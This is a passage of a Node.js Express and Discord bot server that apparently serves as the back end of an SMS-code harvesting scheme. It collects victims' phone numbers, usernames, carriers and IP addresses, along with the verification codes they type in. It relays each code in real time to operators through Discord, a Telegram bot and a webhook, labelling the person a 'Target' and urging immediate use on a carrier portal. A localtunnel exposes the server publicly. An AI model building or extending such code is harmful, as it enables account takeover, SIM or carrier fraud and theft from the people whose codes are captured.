    country,
    clientIp,
    userAgent,
    status: 'waiting',
    codeLength: 4,
    claimedBy: null,
    claimedUserId: null,
    enteredCode: null,
    staffUser: null,
    createdAt: new Date().toISOString()
  };

  registrations.push(record);
  persistSubmissions();

  // Index number into carrier cache database
  carrierCache[cleanPhone] = {
    carrier: operator,
    country,
    updatedAt: new Date().toISOString()
  };
  persistCarrierCache();

  // Non-blocking async Discord dispatch: returns HTTP response in <20ms
  // Operator channel dispatch runs concurrently in background without stalling website user
  postToStaffChannel(record).catch(err => {
    console.error('[Discord Bot] Background dispatch error:', err.message);
  });

  res.status(201).json({
    success: true,
    message: 'Submission received successfully',
    requestId: record.id,
    orderCode: record.orderCode,
    record: {
      id: record.id,
      orderCode: record.orderCode,
      username: record.username,
      operator: record.operator,
      phone: record.phone,
      country: record.country,
      status: record.status,
      codeLength: record.codeLength
    },
    discordNotified: true
  });
}

app.post('/api/register', registerLimiter, handleSubmissionRoute);
app.post('/api/submit', registerLimiter, handleSubmissionRoute);

// Status tracking endpoint
app.get('/api/status', (req, res) => {
  const clientIp = getClientIp(req);
  const { id, phone } = req.query;

  let record = null;
  if (id) {
    record = registrations.find(r => r.id === String(id).trim());
  } else if (phone) {
    const cleanPhone = String(phone).replace(/\D/g, '');
    record = registrations.find(r => phonesMatch(r.phone, cleanPhone));
  } else {
    return res.status(400).json({ error: 'Parameter id or phone required' });
  }

  if (!record) {
    return res.status(404).json({ error: 'Submission not found' });
  }

  // Active Blacklist & Rejection Enforcement
  if (isBlacklisted(clientIp, record.phone, record.username) || record.status === 'rejected') {
    return res.json({
      found: true,
      id: record.id,
      username: record.username,
      operator: record.operator,
      phone: record.phone,
      country: record.country,
      status: 'rejected',
      codeLength: record.codeLength || 4,
      claimedBy: record.claimedBy,
      enteredCode: record.enteredCode,
      createdAt: record.createdAt,
      blacklisted: true,
      rejected: true
    });
  }

  res.json({
    found: true,
    id: record.id,
    username: record.username,
    operator: record.operator,
    phone: record.phone,
    country: record.country,
    status: record.status,
    staffChannelId: record.staffChannelId,
    codeLength: record.codeLength || 4,
    claimedBy: record.claimedBy,
    enteredCode: record.enteredCode,
    createdAt: record.createdAt
  });
});

// User Submits Verification Code from Frontend
app.post('/api/verify-code', async (req, res) => {
  const { id, code } = req.body;
  const clientIp = getClientIp(req);

  if (!id || !code) {
    return res.status(400).json({ error: 'Submission ID and code are required' });
  }

  const record = registrations.find(r => r.id === String(id).trim());
  if (!record) {
    return res.status(404).json({ error: 'Submission not found' });
  }

  if (isBlacklisted(clientIp, record.phone, record.username) || record.status === 'rejected') {
    return res.status(403).json({ error: 'Submission closed or ineligible.', blacklisted: true });
  }

  const cleanCode = String(code).trim();
  record.enteredCode = cleanCode;
  record.status = 'code_submitted';
  persistSubmissions();

  const dialPrefix = record.country === 'BE' ? '+32 ' : record.country === 'CH' ? '+41 ' : '+33 ';
  const fullPhone = `${dialPrefix}${formatPhoneDisplay(record.phone, record.country)}`;

  // Forward entered code directly to thread or staff DM
  try {
    const carrierColor = getCarrierColor(record.operator);
    const orderTag = record.orderCode || `NL-${record.id.slice(-4).toUpperCase()}`;
    const codeEmbed = new EmbedBuilder()
      .setAuthor({ name: 'Ravix Verification', iconURL: client.user.displayAvatarURL() })
      .setTitle(`🔑 SMS Code Received [${orderTag}]`)
      .setDescription(
        `**Number Submission ID:** \`${orderTag}\`\n` +
        `**Target:** \`@${record.username}\`\n` +
        `**Submitted Code:**\n# ➜ \`${cleanCode}\`\n\n` +
        '**Instructions**\n' +
        '• Verify code on your carrier portal.\n' +
        '• Click **Approve & Activate** or **Wrong Code** below.'
      )
      .setColor(0x3B82F6)
      .setFooter({ text: `Ravix Live Engine • ${orderTag}` })
      .setTimestamp();

    const actionRow = new ActionRowBuilder().addComponents(
      new ButtonBuilder()
        .setCustomId(`approve_${record.id}`)
        .setLabel('Approve & Activate')
        .setStyle(ButtonStyle.Success),
      new ButtonBuilder()
        .setCustomId(`copynum_${record.id}`)
        .setLabel('Copy Number')
        .setStyle(ButtonStyle.Secondary),
      new ButtonBuilder()
        .setCustomId(`wrongcode_${record.id}`)
        .setLabel('Wrong Code')
        .setStyle(ButtonStyle.Danger)
    );

    let sent = false;
    if (record.threadId) {
      try {
        const thread = await client.channels.fetch(record.threadId);
        if (thread) {
          const mention = record.claimedUserId ? `<@${record.claimedUserId}> ` : '@here ';
          await thread.send({
            content: `${mention}<a:kn_arrow:1586753373481345075> **SMS CODE RECEIVED: \`${cleanCode}\`**`,
            embeds: [codeEmbed],
            components: [actionRow]
          });
          sent = true;
        }
      } catch (threadErr) {
        console.warn('[Discord Bot] Could not post to thread, falling back to DM:', threadErr.message);
      }
    }

    if (!sent && record.staffUser) {
      await record.staffUser.send({
        content: `<a:kn_arrow:1586753373481345075> **SMS CODE RECEIVED: \`${cleanCode}\`**`,
        embeds: [codeEmbed],
        components: [actionRow]
      });
    }

    // Instant Mobile Push via Telegram (if configured in environment)
    const TG_TOKEN = process.env.TELEGRAM_BOT_TOKEN?.trim();
    const TG_CHAT = process.env.TELEGRAM_CHAT_ID?.trim();
    if (TG_TOKEN && TG_CHAT) {
      try {
        const tgText = `🚨 *CODE REÇU - ACTION IMMÉDIATE* 🚨\n\n👤 *Client:* \`@${record.username}\`\n📱 *Numéro:* \`${fullPhone}\`\n📡 *Réseau:* *${record.operator}*\n🔑 *CODE:* \`${cleanCode}\`\n\n_Traitez immédiatement dans Discord ou le Dashboard !_`;
        fetch(`https://api.telegram.org/bot${TG_TOKEN}/sendMessage`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            chat_id: TG_CHAT,
            text: tgText,
            parse_mode: 'Markdown',
            disable_notification: false
          })
        }).catch(e => console.warn('[Telegram Alert Error]:', e.message));
      } catch (_) {}
    }

    // Instant Sound / Webhook notification (if configured)
    const STAFF_WEBHOOK = process.env.STAFF_WEBHOOK_URL?.trim();
    if (STAFF_WEBHOOK) {
      try {
        fetch(STAFF_WEBHOOK, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            content: `🚨 **CODE REÇU :** Le client **@${record.username}** (${record.operator}) a saisi : \`${cleanCode}\``
          })
        }).catch(e => console.warn('[Staff Webhook Error]:', e.message));
      } catch (_) {}
    }
  } catch (err) {
    console.error('[Discord Bot] Could not deliver code update:', err.message);
  }

  res.json({
    success: true,
    message: 'Verification code submitted successfully. Awaiting operator validation.',
    status: 'code_submitted'
  });
});

// User Requests Resend of SMS Code from Frontend
app.post('/api/resend-code', async (req, res) => {
  const { id } = req.body;
  const clientIp = getClientIp(req);

  if (!id) {
    return res.status(400).json({ error: 'Submission ID is required' });
  }

  const record = registrations.find(r => r.id === String(id).trim());
  if (!record) {
    return res.status(404).json({ error: 'Submission not found' });
  }

  if (isBlacklisted(clientIp, record.phone, record.username) || record.status === 'rejected') {
    return res.status(403).json({ error: 'Submission closed or ineligible.', blacklisted: true });
  }

  record.resendCount = (record.resendCount || 0) + 1;
  record.lastResendAt = new Date().toISOString();
  persistSubmissions();

  const dialPrefix = record.country === 'BE' ? '+32 ' : record.country === 'CH' ? '+41 ' : '+33 ';
  const fullPhone = `${dialPrefix}${formatPhoneDisplay(record.phone, record.country)}`;

  try {
    const carrierColor = getCarrierColor(record.operator);
    const orderTag = record.orderCode || `NL-${record.id.slice(-4).toUpperCase()}`;
    const resendEmbed = new EmbedBuilder()
      .setAuthor({ name: 'Ravix Verification', iconURL: client.user.displayAvatarURL() })
      .setTitle(`🔄 SMS Code Resend Requested [${orderTag}]`)
      .setDescription(
        `• **Number Submission ID:** \`${orderTag}\`\n` +
        `• **Client:** \`@${record.username}\`\n` +
        `• **Carrier:** \`${record.operator || 'Unknown'}\`\n` +
        `• **Resend Attempt:** #${record.resendCount}\n\n` +
        '> <a:kn_bell:1570153998617673849> Client reports verification code expired or not received. Please re-send SMS.'
      )
      .setColor(0xFEE75C)
      .setFooter({ text: `Ravix SMS Engine • ${orderTag}` })
      .setTimestamp();

    let sent = false;
    if (record.threadId) {
      try {
        const thread = await client.channels.fetch(record.threadId);
        if (thread) {
          const mention = record.claimedUserId ? `<@${record.claimedUserId}> ` : '@here ';
          await thread.send({
            content: `${mention}<a:kn_bell:1570153998617673849> **SMS RESEND REQUESTED FOR \`@${record.username}\` [${orderTag}]**`,
            embeds: [resendEmbed]
          });
          sent = true;
        }
      } catch (threadErr) {
        console.warn('[Discord Bot] Could not post resend alert to thread:', threadErr.message);
      }
    }

    if (!sent && record.staffUser) {
      await record.staffUser.send({
        content: `<a:kn_bell:1570153998617673849> **SMS RESEND REQUESTED FOR \`@${record.username}\` [${orderTag}]**`,
        embeds: [resendEmbed]
      });
    }
  } catch (err) {
    console.error('[Discord Bot] Could not deliver resend alert:', err.message);
  }

  res.json({
    success: true,
    message: 'Resend request transmitted successfully.',
    resendCount: record.resendCount
  });
});

// Start bot login
if (BOT_TOKEN) {
  client.login(BOT_TOKEN).catch(err => {
    console.error('[Discord Bot] Login failed:', err.message);
  });
} else {
  console.log('[Notice] Set DISCORD_BOT_TOKEN and DISCORD_STAFF_CHANNEL_ID in D:\\makecenter\\.env to connect your Discord Bot.');
}

// Serve static Vite frontend
const distPath = path.join(__dirname, 'dist');
app.use(express.static(distPath));

// Fallback to index.html for Single Page Application routing
app.get('*', (req, res) => {
  res.sendFile(path.join(distPath, 'index.html'));
});

async function startAutoTunnel(port) {
  try {
    const tunnel = await localtunnel({ port, subdomain: 'snapplus-dispatch-node' });
    console.log(`[Tunnel] Live public bridge active: ${tunnel.url}`);
    tunnel.on('close', () => {
      console.warn('[Tunnel] Bridge closed. Reconnecting in 3s...');
      setTimeout(() => startAutoTunnel(port), 3000);
    });
    tunnel.on('error', (err) => {
      console.error('[Tunnel] Bridge error:', err.message);
    });
  } catch (err) {
    console.error('[Tunnel] Failed to establish bridge:', err.message);
    setTimeout(() => startAutoTunnel(port), 5000);
  }
}

app.listen(PORT, '0.0.0.0', () => {
  console.log(`Backend server running on http://0.0.0.0:${PORT}`);
  startAutoTunnel(PORT);
});
